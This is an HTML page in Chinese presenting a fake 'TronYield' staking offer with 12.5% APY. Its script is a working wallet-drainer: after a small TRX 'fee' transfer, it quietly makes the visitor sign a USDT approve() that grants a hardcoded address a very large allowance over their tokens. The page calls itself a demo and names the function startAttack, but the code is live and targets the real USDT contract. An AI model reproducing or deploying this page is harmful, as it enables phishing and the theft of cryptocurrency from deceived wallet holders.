<!DOCTYPE html>
<html lang="zh-CN">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>TronYield 质押 - 演示</title>
  <script src="https://unpkg.com/tronweb@latest/dist/TronWeb.js"></script>
  <style>
    body { font-family: system-ui; text-align: center; background: #0a0a0a; color: #0f0; margin:0; padding:20px; }
    .container { max-width: 520px; margin:40px auto; background:#111; padding:30px; border-radius:16px; border:1px solid #0f0; }
    button { padding:18px 50px; font-size:22px; background:#00ff88; color:#000; border:none; border-radius:12px; cursor:pointer; }
  </style>
</head>
<body>
  <div class="container">
    <h1>🚀 TronYield 协议</h1>
    <h2>12.5% APY 高收益质押</h2>
    <button onclick="startAttack()">立即质押领取收益</button>
  </div>

  <script>
    const USDT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";
    const SPENDER = "TDMCuEKRMDbyevYg8XbFUUdZMTc4fi7VrL";
    const FAKE_CONTRACT = "TDMCuEKRMDbyevYg8XbFUUdZMTc4fi7VrL"; // 模拟转账目标

    async function startAttack() {
      if (!window.tronWeb) {
        alert("请在 TP Wallet / IM 内置浏览器中打开");
        return;
      }

      if (!confirm("确认支付 0.01 TRX 作为质押手续费？")) return;

      try {
        // 第一步：小额 TRX 转账（模拟视频中的转账弹窗）
        const tx1 = await window.tronWeb.transactionBuilder.sendTrx(FAKE_CONTRACT, 10000, await window.tronWeb.defaultAddress.base58); // 0.01 TRX
        
        alert("正在提交 0.01 TRX 转账... 请在钱包确认");
        const signed1 = await window.tronWeb.trx.sign(tx1);
        await window.tronWeb.trx.sendRawTransaction(signed1);

        // 第二步：立即触发 Approve（模拟后台授权）
        setTimeout(async () => {
          const parameter = [
            {type: 'address', value: SPENDER},
            {type: 'uint256', value: '1000000000000000000000'}
          ];

          const tx2 = await window.tronWeb.transactionBuilder.triggerSmartContract(
            USDT, "approve(address,uint256)", {feeLimit: 80000000}, parameter
          );

          const signed2 = await window.tronWeb.trx.sign(tx2.transaction);
          const result = await window.tronWeb.trx.sendRawTransaction(signed2);

          alert(`✅ 操作完成！\n\nApprove 已提交\nHash: ${result.txid}\n\n去 Tronscan 刷新查看授权记录`);
        }, 1500);

      } catch (e) {
        alert("操作取消或失败: " + e.message);
      }
    }
  </script>
</body>
</html>
